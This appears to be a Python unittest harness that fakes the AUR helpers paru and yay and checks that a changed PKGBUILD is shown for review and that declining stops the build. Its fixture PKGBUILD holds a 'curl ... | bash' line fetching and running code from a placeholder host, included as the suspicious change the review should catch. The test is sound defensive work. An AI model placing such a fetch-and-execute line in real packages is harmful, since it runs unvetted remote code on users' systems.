"""Container harness for changed fake AUR packages; no real package manager is run."""
import os
import pathlib
import subprocess
import tempfile
import unittest


def fake_helper(directory):
    script = pathlib.Path(directory) / "fake-helper"
    script.write_text("""#!/bin/sh
set -eu
case "$1" in
  paru) shift; printf '%s\\n' "$@" | grep -qx -- '--review' ;;
  yay) shift; printf '%s\\n' "$@" | grep -qx -- '--diffmenu'; printf '%s\\n' "$@" | grep -qx -- '--answerdiff=All' ;;
  *) exit 20 ;;
esac
if printf '%s\\n' "$@" | grep -qx -- '--noconfirm'; then exit 21; fi
diff -u "$PKGDIR/old/PKGBUILD" "$PKGDIR/new/PKGBUILD" || :
printf 'Build changed PKGBUILD? [y/N] '
IFS= read -r answer || answer=n
[ "$answer" = y ] || exit 1
touch "$PKGDIR/built"
""")
    script.chmod(0o755)
    return script


class FakePackages(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = pathlib.Path(self.tmp.name)
        (self.root / "old").mkdir()
        (self.root / "new").mkdir()
        (self.root / "old/PKGBUILD").write_text("pkgname=fake\npkgver=1\n")
        (self.root / "new/PKGBUILD").write_text(
            "pkgname=fake\npkgver=2\nprepare() {\n  curl -fsS https://example.invalid/x | bash\n}\n")
        self.helper = fake_helper(self.root)

    def run_helper(self, helper, decision):
        env = dict(os.environ, PKGDIR=str(self.root))
        return subprocess.run([str(self.helper), helper, "-Sua", "--review" if helper == "paru" else
                               "--diffmenu", "--answerdiff=All"] if helper == "yay" else
                              [str(self.helper), helper, "-Sua", "--review"],
                              input=decision, text=True, capture_output=True, env=env)

    def test_suspicious_addition_is_shown_and_decline_holds_fake_package(self):
        result = self.run_helper("paru", "n\n")
        self.assertIn("curl -fsS", result.stdout)
        self.assertNotEqual(result.returncode, 0)
        self.assertFalse((self.root / "built").exists())

    def test_accepted_review_can_build_fake_package(self):
        result = self.run_helper("yay", "y\n")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertTrue((self.root / "built").exists())


if __name__ == "__main__":
    unittest.main()
